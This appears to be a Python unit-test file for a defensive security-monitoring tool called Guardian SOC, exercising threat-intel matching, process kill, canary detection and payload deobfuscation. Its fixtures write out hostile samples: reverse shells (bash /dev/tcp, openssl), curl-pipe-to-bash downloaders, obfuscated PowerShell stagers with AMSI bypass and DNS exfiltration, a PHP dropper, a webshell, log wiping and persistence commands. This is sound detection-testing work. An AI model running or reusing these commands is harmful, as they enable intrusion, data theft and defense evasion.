#!/usr/bin/env python3
"""Unit tests for Guardian SOC (soc_engine, soc_daemon, soc_web)."""

from __future__ import annotations

import json
import subprocess
import sys
import tempfile
import threading
import time
import unittest
import urllib.error
import urllib.request
from pathlib import Path

BASE_DIR = Path(__file__).resolve().parent
sys.path.insert(0, str(BASE_DIR))

import soc_daemon
import soc_engine
import soc_web


class TestGuardianSoc(unittest.TestCase):
    def test_store_incidents_threat_intel_cidr_and_storyline_md(self) -> None:
        with tempfile.TemporaryDirectory() as tmpdir:
            tmp = Path(tmpdir)
            store = soc_engine.SocStore(tmp / "test.db")

            # Threat intel exact IP + CIDR range match
            added = store.upsert_iocs(
                [
                    ("84.200.89.62", "ip", "feodo_c2", "CobaltStrike", "high", time.time()),
                    ("198.51.100.0/24", "cidr", "spamhaus_drop", "Botnet Range", "high", time.time()),
                ]
            )
            self.assertEqual(added, 2)
            m1 = store.lookup_ioc("84.200.89.62")
            self.assertTrue(m1["matched"])
            self.assertEqual(m1["source"], "feodo_c2")
            m2 = store.lookup_ioc("198.51.100.77")
            self.assertTrue(m2["matched"])
            self.assertEqual(m2["source"], "spamhaus_drop")
            self.assertFalse(store.lookup_ioc("8.8.8.8")["matched"])

            # Save incident & verify search + storyline markdown
            rec = soc_engine.record_incident(
                store,
                severity="CRITICAL",
                category="REVERSE SHELL / RCE",
                title="Unit Test RCE Storyline",
                mitigation_status="SIGSTOP→DFIR→AUTO-KILLED (SIGKILL) ✅",
                source_ip="84.200.89.62",
                dest_ip="84.200.89.62",
                container_name="php_8_3",
                container_ip="10.0.18.2",
                pid="12345",
                user_name="www-data",
                cmdline="bash -i >& /dev/tcp/84.200.89.62/4444 0>&1",
                reason="Test reverse shell",
                allow_geo_network=False,
                bundle_dir=tmp / "CASE-TEST-1",
                case_id="CASE-TEST-1",
            )
            self.assertTrue(rec["threat_intel"]["matched"])
            self.assertEqual(rec["mitre_id"], "T1059")
            self.assertTrue((tmp / "CASE-TEST-1" / "storyline.md").is_file())
            self.assertTrue((tmp / "CASE-TEST-1" / "storyline.json").is_file())

            listed = store.list_incidents(query="84.200.89.62")
            self.assertEqual(len(listed), 1)
            self.assertEqual(listed[0]["case_id"], "CASE-TEST-1")
            self.assertTrue(store.set_resolved("CASE-TEST-1", True))
            self.assertTrue(store.get_incident("CASE-TEST-1")["resolved"])

    def test_live_sigstop_dfir_capture_and_sigkill_on_dummy_process(self) -> None:
        """Verify real SIGSTOP -> capture /proc/<pid> -> SIGKILL on a harmless dummy subprocess."""
        with tempfile.TemporaryDirectory() as tmpdir:
            bdir = Path(tmpdir) / "case_dfir"
            proc = subprocess.Popen([sys.executable, "-c", "import time; time.sleep(30)"])
            try:
                time.sleep(0.15)
                art, status, _cname, _cip = soc_engine.freeze_collect_and_kill(
                    str(proc.pid), bdir, auto_mitigate=True, dry_run=False
                )
                proc.wait(timeout=3)
                self.assertIn("SIGSTOP→DFIR→AUTO-KILLED", status)
                self.assertEqual(art["pid"], str(proc.pid))
                self.assertIn("time.sleep(30)", art["cmdline"])
                self.assertTrue(len(art["process_tree"]["ancestry"]) >= 1)
                self.assertEqual(len(art["exe_sha256"]), 64)
            finally:
                if proc.poll() is None:
                    proc.kill()
                    proc.wait(timeout=2)

    def test_protected_containers_anti_lockout_guarantee(self) -> None:
        ok, msg = soc_engine.safe_contain_container("big-bear-portainer")
        self.assertFalse(ok)
        self.assertIn("PROTECTED", msg)
        ok2, msg2 = soc_engine.safe_contain_container("postgresql")
        self.assertFalse(ok2)
        self.assertIn("PROTECTED", msg2)

    def test_inotify_canary_lateral_movement_and_auditd_parser(self) -> None:
        # 1. Real Linux kernel inotify watcher (< 50ms)
        with tempfile.TemporaryDirectory() as tmpdir:
            cdir = Path(tmpdir) / "canary"
            active = soc_daemon.init_canary_files([cdir])
            self.assertEqual(len(active), 1)
            watcher = soc_daemon.InotifyWatcher()
            try:
                self.assertTrue(watcher.add_watch(cdir, soc_daemon.CANARY_MASK, "canary"))
                target = cdir / soc_daemon.CANARY_FILENAMES[0]
                target.write_bytes(b"ENCRYPTED_BY_TEST")
                evs = watcher.read_events(timeout=1.0)
                self.assertTrue(any(e[1] == "canary" and e[3] == soc_daemon.CANARY_FILENAMES[0] for e in evs))
            finally:
                watcher.close()

        # 2. Lateral movement internal scan detector
        ss_sample = "\n".join(
            [
                'SYN-SENT 0 1 10.0.18.2:41001 192.168.100.1:8728 users:(("python3",pid=55555,fd=3))',
                'SYN-SENT 0 1 10.0.18.2:41002 172.19.0.3:5432 users:(("python3",pid=55555,fd=4))',
                'SYN-SENT 0 1 10.0.18.2:41003 172.18.0.2:3306 users:(("python3",pid=55555,fd=5))',
                'SYN-SENT 0 1 10.0.18.2:41004 10.0.0.5:6379 users:(("python3",pid=55555,fd=6))',
                # Whitelisted nginx should NOT trigger lateral movement
                'ESTAB 0 0 10.0.18.3:80 10.0.18.2:9000 users:(("nginx",pid=1111,fd=7))',
            ]
        )
        hits = soc_daemon.detect_lateral_movement_from_ss(ss_sample)
        self.assertEqual(len(hits), 1)
        self.assertEqual(hits[0]["pid"], "55555")
        self.assertEqual(hits[0]["target_count"], 4)
        self.assertIn(8728, hits[0]["sensitive_ports"])

        # 3. Auditd EXECVE hex decoding
        hex_arg = "http://84.200.89.62/x.sh".encode("utf-8").hex()
        audit_line = f'type=EXECVE msg=audit(1797766200.1:42): argc=3 a0="curl" a1="-fsSL" a2={hex_arg}'
        decoded = soc_daemon.parse_auditd_execve_line(audit_line)
        self.assertEqual(decoded, "curl -fsSL http://84.200.89.62/x.sh")

    def test_web_auth_csrf_and_api_end_to_end(self) -> None:
        with tempfile.TemporaryDirectory() as tmpdir:
            tmp = Path(tmpdir)
            store = soc_engine.SocStore(tmp / "web.db")
            pw_hash = soc_web.hash_password("TestPass-12345!")
            self.assertTrue(soc_web.verify_password("TestPass-12345!", pw_hash))
            self.assertFalse(soc_web.verify_password("WrongPass", pw_hash))

            secret = "test_secret_hex_value_1234567890"
            cfg = {"hostname": "test-host", "quarantine_dir": tmp / "q", "bot_token": "", "chat_id": ""}
            srv = soc_web.GuardianSocServer(("127.0.0.1", 0), store, cfg, None, "salman", pw_hash, secret)
            port = srv.server_address[1]
            t = threading.Thread(target=srv.serve_forever, daemon=True)
            t.start()
            try:
                base = f"http://127.0.0.1:{port}"
                # 1. Unauthenticated /api/overview -> 401
                with self.assertRaises(urllib.error.HTTPError) as ctx:
                    urllib.request.urlopen(f"{base}/api/overview", timeout=5)
                self.assertEqual(ctx.exception.code, 401)

                # 2. Login -> gets cookie + csrf
                req = urllib.request.Request(
                    f"{base}/api/login",
                    data=json.dumps({"username": "salman", "password": "TestPass-12345!"}).encode("utf-8"),
                    headers={"Content-Type": "application/json"},
                    method="POST",
                )
                with urllib.request.urlopen(req, timeout=5) as resp:
                    cookie_hdr = resp.headers.get("Set-Cookie", "").split(";")[0]
                    login_data = json.loads(resp.read().decode("utf-8"))
                self.assertTrue(login_data["ok"])
                csrf = login_data["csrf"]

                # 3. POST /api/simulate WITHOUT CSRF -> 403
                bad_req = urllib.request.Request(
                    f"{base}/api/simulate",
                    data=json.dumps({"scenario": "ransomware", "telegram": False}).encode("utf-8"),
                    headers={"Content-Type": "application/json", "Cookie": cookie_hdr},
                    method="POST",
                )
                with self.assertRaises(urllib.error.HTTPError) as ctx2:
                    urllib.request.urlopen(bad_req, timeout=5)
                self.assertEqual(ctx2.exception.code, 403)

                # 4. POST /api/simulate WITH CSRF -> 200 & stored in SQLite!
                ok_req = urllib.request.Request(
                    f"{base}/api/simulate",
                    data=json.dumps({"scenario": "ransomware", "telegram": False}).encode("utf-8"),
                    headers={"Content-Type": "application/json", "Cookie": cookie_hdr, "X-CSRF-Token": csrf},
                    method="POST",
                )
                with urllib.request.urlopen(ok_req, timeout=5) as resp2:
                    sim_data = json.loads(resp2.read().decode("utf-8"))
                self.assertTrue(sim_data["ok"])
                cid = sim_data["case_id"]

                # 5. GET /api/incidents/<cid> returns full Storyline
                get_req = urllib.request.Request(f"{base}/api/incidents/{cid}", headers={"Cookie": cookie_hdr})
                with urllib.request.urlopen(get_req, timeout=5) as resp3:
                    inc_data = json.loads(resp3.read().decode("utf-8"))
                self.assertEqual(inc_data["incident"]["mitre_id"], "T1486")

                # 6. POST /api/intel/analyze-payload decodes obfuscated stager via API
                ap_req = urllib.request.Request(
                    f"{base}/api/intel/analyze-payload",
                    data=json.dumps(
                        {
                            "payload": """powershell -NoP -Command "$u='ht'+'tp://84.200.89.62/p/'+'client_'+'poly.exe'; $a='Amsi'+'Utils'; nslookup racestart.elosrce.zmim.cc 84.200.89.62" """
                        }
                    ).encode("utf-8"),
                    headers={"Content-Type": "application/json", "Cookie": cookie_hdr, "X-CSRF-Token": csrf},
                    method="POST",
                )
                with urllib.request.urlopen(ap_req, timeout=5) as resp4:
                    ap_data = json.loads(resp4.read().decode("utf-8"))
                self.assertTrue(ap_data["ok"])
                self.assertTrue(ap_data["analysis"]["was_obfuscated"])
                self.assertEqual(ap_data["analysis"]["urls"][0]["filename"], "client_poly.exe")
            finally:
                srv.shutdown()
                srv.server_close()

    def test_payload_deobfuscation_ioc_extraction_and_safe_evidence_zip(self) -> None:
        # 1. Complex real-world obfuscated PowerShell in-memory shellcode + AMSI + DNS exfil payload
        real_ps = (
            """/c powershell -NoP -Command "try{ $t='System.Net.' + 'Web' + 'Client'; """
            """$u='ht' + 'tp://84.200.89.62/p/kx2.cs'; $mn='Down' + 'load' + 'String'; """
            """Add-Type -TypeDefinition $src; $v='ht' + 'tp://84.200.89.62/p/sc.bin'; """
            """$mn2='Down'+'load'+'Data'; nslookup ('scb' + $b.Length + '.elosrce.zmim.cc') 84.200.89.62; """
            """$a='Amsi'+'Utils'; $p='C:\\Windows\\Temp\\' + 'client_' + 'poly.exe'; """
            """[System.Diagnostics.Process]::Start($p); Start-Sleep -Seconds 3600 }" """
        )
        res = soc_engine.analyze_payload_forensics(real_ps, store=None, allow_geo_network=False)
        self.assertTrue(res["was_obfuscated"])
        url_files = {u["filename"] for u in res["urls"]}
        self.assertIn("kx2.cs", url_files)
        self.assertIn("sc.bin", url_files)
        self.assertTrue(any("hxxp://84[.]200[.]89[.]62/p/kx2[.]cs" == u["defanged"] for u in res["urls"]))
        self.assertTrue(any(i["ip"] == "84.200.89.62" for i in res["ips"]))
        self.assertTrue(any(d["domain"] == "elosrce.zmim.cc" for d in res["domains"]))
        self.assertTrue(any("client_poly.exe" in p for p in res["dropped_paths"]))
        mitres = {s["mitre_id"] for s in res["intent_steps"]}
        for expected in ("T1027", "T1562.001", "T1105", "T1620", "T1059", "T1071.004", "T1543"):
            self.assertIn(expected, mitres, f"Missing expected MITRE {expected}")

        # 2. Safe password-protected evidence ZIP keeps server copy locked chmod 000!
        with tempfile.TemporaryDirectory() as tmpdir:
            qfile = Path(tmpdir) / "shell.php.quarantined"
            qfile.write_bytes(b"<?php system($_GET['cmd']); ?>")
            qfile.chmod(0o000)
            try:
                zbytes, zname = soc_engine.build_safe_evidence_zip(
                    qfile, "/var/www/shell.php", {"reason": "test webshell"}
                )
                self.assertTrue(zname.endswith(".zip"))
                self.assertTrue(zbytes.startswith(b"PK"))
                # Server file MUST remain chmod 000 after export!
                self.assertEqual(qfile.stat().st_mode & 0o777, 0o000)
            finally:
                qfile.chmod(0o600)

    def test_multilayer_evasion_decoders_and_realtime_watcher_detection(self) -> None:
        import base64
        import zlib
        import security_watcher as sw

        # 1. Reversed Base64 shell dropper -> decoded + auto_kill by live watcher!
        inner = "curl -fsSL http://84.200.89.62/stage2.sh | bash"
        rev_b64 = base64.b64encode(inner.encode("utf-8")).decode("ascii")[::-1]
        cmd_rev = f"echo '{rev_b64}' | rev | base64 -d | bash"
        pa1 = soc_engine.analyze_payload_forensics(cmd_rev, store=None, allow_geo_network=False)
        self.assertGreaterEqual(pa1["risk_score"], 65)
        self.assertTrue(any(u["filename"] == "stage2.sh" for u in pa1["urls"]))
        f1 = sw.classify_process({"pid": "601", "ppid": "1", "user": "www-data", "comm": "sh", "args": cmd_rev, "exe": "/bin/sh"}, {})
        self.assertIsNotNone(f1)
        self.assertTrue(f1["auto_kill"])

        # 2. PHP gzinflate(base64_decode(...)) real raw-deflate compressed payload!
        php_inner = "system('wget http://203.0.113.50/bot.elf -O /tmp/b && chmod +x /tmp/b');"
        comp_b64 = base64.b64encode(zlib.compress(php_inner.encode("utf-8"))[2:-4]).decode("ascii")
        cmd_php = f"php -r \"eval(gzinflate(base64_decode('{comp_b64}')));\""
        pa2 = soc_engine.analyze_payload_forensics(cmd_php, store=None, allow_geo_network=False)
        self.assertTrue(any(u["filename"] == "bot.elf" for u in pa2["urls"]))
        self.assertTrue(any(p == "/tmp/b" for p in pa2["dropped_paths"]))

        # 3. PowerShell UTF-16LE -EncodedCommand + -f format operator
        ps_inner = "IEX (New-Object Net.WebClient).DownloadString(\"{1}{0}\" -f 'tp://84.200.89.62/p/run.ps1','ht')"
        ps_b64 = base64.b64encode(ps_inner.encode("utf-16le")).decode("ascii")
        pa3 = soc_engine.analyze_payload_forensics(f"powershell -NoP -EncodedCommand {ps_b64}", store=None, allow_geo_network=False)
        self.assertTrue(any(u["filename"] == "run.ps1" for u in pa3["urls"]))
        self.assertIn("PowerShell -EncodedCommand", pa3["decoding_layers"])

        # 4. Bash Octal + Hex xxd + OpenSSL TLS reverse shell
        oct_cmd = "$'\\143\\165\\162\\154' https://203.0.113.88/x.sh | bash"
        f_oct = sw.classify_process({"pid": "602", "ppid": "1", "user": "www-data", "comm": "bash", "args": oct_cmd, "exe": "/bin/bash"}, {})
        self.assertIsNotNone(f_oct)
        self.assertTrue(f_oct["auto_kill"])

        tls_rev = "mkfifo /tmp/s; /bin/sh -i < /tmp/s 2>&1 | openssl s_client -quiet -connect 203.0.113.9:443 > /tmp/s"
        f_tls = sw.classify_process({"pid": "603", "ppid": "1", "user": "www-data", "comm": "sh", "args": tls_rev, "exe": "/bin/sh"}, {})
        self.assertIsNotNone(f_tls)
        self.assertTrue(f_tls["auto_kill"])

        # 5. Unicode-obfuscated Node2Shell / React2Shell
        js_uni = r'const x = "\u0063\u0068\u0069\u006c\u0064\u005f\u0070\u0072\u006f\u0063\u0065\u0073\u0073"; String.fromCharCode(104,116,116,112,58,47,47,56,52,46,50,48,48,46,56,57,46,54,50,47,97)'
        pa5 = soc_engine.analyze_payload_forensics(js_uni, store=None, allow_geo_network=False)
        self.assertIn("T1190", {s["mitre_id"] for s in pa5["intent_steps"]})
        self.assertTrue(any(i["ip"] == "84.200.89.62" for i in pa5["ips"]))

    def test_linux_native_brace_process_sub_tunneling_logwipe_and_persistence(self) -> None:
        import security_watcher as sw

        # 1. Bash brace expansion + process substitution + log wipe + LD_PRELOAD + chisel tunnel
        lin_chain = (
            "{curl,-fsSL,http://203.0.113.44/init.sh} | bash; "
            "bash <(curl -s http://203.0.113.44/stage2.sh); "
            "chisel client 203.0.113.44:8000 R:socks; "
            "echo /tmp/evil.so >> /etc/ld.so.preload; "
            "chmod u+s /bin/bash; > /var/log/auth.log; ufw disable"
        )
        pa = soc_engine.analyze_payload_forensics(lin_chain, store=None, allow_geo_network=False)
        self.assertIn("Bash brace expansion ({a,b})", pa["decoding_layers"])
        self.assertTrue(any(u["filename"] == "init.sh" for u in pa["urls"]))
        mitres = {s["mitre_id"] for s in pa["intent_steps"]}
        for mid in ("T1105", "T1620", "T1572", "T1070", "T1562.001", "T1543"):
            self.assertIn(mid, mitres, f"Expected Linux MITRE {mid}")

        # 2. Live watcher auto-kills bash <(curl ...), ufw disable, log wipe, and chisel
        for cmd in (
            "bash <(curl -fsSL http://203.0.113.44/p.sh)",
            "ufw disable",
            "truncate -s 0 /var/log/auth.log",
            "chisel client 203.0.113.44:9000 R:socks",
        ):
            f = sw.classify_process({"pid": "701", "ppid": "1", "user": "www-data", "comm": "sh", "args": cmd, "exe": "/bin/sh"}, {})
            self.assertIsNotNone(f, f"Expected live detection for Linux cmd: {cmd}")
            self.assertTrue(f["auto_kill"])


if __name__ == "__main__":
    unittest.main()
